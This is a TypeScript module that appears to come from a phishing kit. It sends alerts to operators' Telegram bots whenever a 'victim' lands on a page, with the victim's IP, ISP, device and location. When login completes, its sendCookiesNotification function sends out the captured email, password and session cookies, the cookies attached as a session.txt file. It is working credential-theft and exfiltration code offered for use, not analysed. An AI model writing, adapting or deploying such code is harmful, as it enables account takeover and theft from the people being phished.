import { logger } from '../utils/logger.util';
import prisma from '../config/database';

interface SessionInfo {
  email?: string | null;
  ipAddress?: string | null;
  userAgent?: string | null;
  isp?: string | null;
  country?: string | null;
  city?: string | null;
  password?: string | null;
}

function getDeviceType(userAgent: string | null | undefined): string {
  if (!userAgent) return '💻 PC';
  const ua = userAgent.toLowerCase();
  if (/iphone/.test(ua)) return '\uD83D\uDCF1 iPhone';
  if (/android/.test(ua) && /mobile/.test(ua)) return '\uD83D\uDCF1 Android Mobile';
  if (/ipad/.test(ua)) return '\uD83D\uDCF1 iPad';
  if (/android/.test(ua)) return '\uD83D\uDCF1 Android Tablet';
  return '\uD83D\uDCBB PC';
}

async function getActiveBots(userId?: string): Promise<Array<{ id: string; token: string; chatId: string; name: string }>> {
  try {
    return await prisma.telegramBot.findMany({
      where: {
        active: true,
        // Match bots owned by this user OR global bots (userId:null = created before per-user system)
        ...(userId ? { OR: [{ userId }, { userId: null }] } : {}),
      },
    });
  } catch (err: any) {
    logger.error('[TELEGRAM] Failed to load bots from DB:', err.message);
    return [];
  }
}

async function sendText(token: string, chatId: string, text: string): Promise<void> {
  const res = await fetch(`https://api.telegram.org/bot${token}/sendMessage`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ chat_id: chatId, text }),
  });
  if (!res.ok) throw new Error(`${res.status}: ${await res.text()}`);
}

async function sendFile(token: string, chatId: string, content: string, filename: string, caption: string): Promise<void> {
  const boundary = '----FormBoundary' + Math.random().toString(36).slice(2);
  const encoder = new TextEncoder();

  const fileBytes = encoder.encode(content);
  const preamble = encoder.encode(
    `--${boundary}\r\nContent-Disposition: form-data; name="chat_id"\r\n\r\n${chatId}\r\n` +
    `--${boundary}\r\nContent-Disposition: form-data; name="caption"\r\n\r\n${caption}\r\n` +
    `--${boundary}\r\nContent-Disposition: form-data; name="document"; filename="${filename}"\r\nContent-Type: text/plain\r\n\r\n`
  );
  const closing = encoder.encode(`\r\n--${boundary}--\r\n`);

  const body = new Uint8Array(preamble.length + fileBytes.length + closing.length);
  body.set(preamble, 0);
  body.set(fileBytes, preamble.length);
  body.set(closing, preamble.length + fileBytes.length);

  const res = await fetch(`https://api.telegram.org/bot${token}/sendDocument`, {
    method: 'POST',
    headers: { 'Content-Type': `multipart/form-data; boundary=${boundary}` },
    body,
  });
  if (!res.ok) throw new Error(`${res.status}: ${await res.text()}`);
}

async function broadcast(text: string, userId?: string): Promise<void> {
  const bots = await getActiveBots(userId);
  if (!bots.length) {
    logger.info('[TELEGRAM] No active bots — skipping');
    return;
  }
  await Promise.allSettled(
    bots.map(async (bot) => {
      try {
        await sendText(bot.token, bot.chatId, text);
        logger.info(`[TELEGRAM] Sent via "${bot.name}"`);
      } catch (err: any) {
        logger.error(`[TELEGRAM] Failed via "${bot.name}":`, err.message);
      }
    }),
  );
}

async function broadcastFile(content: string, filename: string, caption: string, userId?: string): Promise<void> {
  const bots = await getActiveBots(userId);
  if (!bots.length) return;
  await Promise.allSettled(
    bots.map(async (bot) => {
      try {
        await sendFile(bot.token, bot.chatId, content, filename, caption);
        logger.info(`[TELEGRAM] File sent via "${bot.name}"`);
      } catch (err: any) {
        logger.error(`[TELEGRAM] File failed via "${bot.name}":`, err.message);
      }
    }),
  );
}

/**
 * ALERT — fires when a victim lands (session start).
 * Shows device type, ISP, IP.
 * ONLY sends to bots belonging to the campaign owner (userId).
 */
export async function sendAlertNotification(session: SessionInfo, userId?: string): Promise<void> {
  const device = getDeviceType(session.userAgent);
  const text = [
    '|----------|',
    '\uD83D\uDEA8\uD83D\uDEA8\uD83D\uDEA8 NEW VICTIM \uD83D\uDEA8\uD83D\uDEA8\uD83D\uDEA8',
    '|--------------|',
    '',
    `Device    : ${device}`,
    `ISP       : ${session.isp || 'Unknown'}`,
    `Client IP : ${session.ipAddress || 'Unknown'}`,
    `Country   : ${session.country || '?'} | City: ${session.city || '?'}`,
    `User Agent: ${session.userAgent || 'Unknown'}`,
  ].join('\n');
  await broadcast(text, userId);
}

/**
 * COOKIES — fires when authentication completes.
 * Sends full info message + session.txt file attachment.
 * ONLY sends to bots belonging to the campaign owner (userId).
 */
export async function sendCookiesNotification(session: SessionInfo, cookiesJson: string, userId?: string): Promise<void> {
  const device = getDeviceType(session.userAgent);
  const text = [
    '|----------|',
    '\uD83D\uDD25\uD83D\uDD25\uD83D\uDD25FIOONA COOKIES\uD83D\uDD25\uD83D\uDD25\uD83D\uDD25',
    '|--------------|',
    '',
    'Login INFO\uD83D\uDD25\uD83D\uDD25\uD83D\uDD25:',
    ` Online ID : ${session.email || 'Unknown'}`,
    ` Passcode  : ${session.password || '--------'}`,
    '',
    '|---------------',
    'I N F O | I P',
    '-------------------|',
    `Device    : ${device}`,
    `ISP       : ${session.isp || 'Unknown'}`,
    `Client IP : ${session.ipAddress || 'Unknown'}`,
    `User Agent: ${session.userAgent || 'Unknown'}`,
    `Country   : ${session.country || '?'} | City: ${session.city || '?'}`,
  ].join('\n');

  // Send the message first
  await broadcast(text, userId);

  // Then send session.txt file
  await broadcastFile(
    cookiesJson,
    'session.txt',
    `\u2705 ${session.email || 'account'} \u2014 cookies`,
    userId,
  );
}
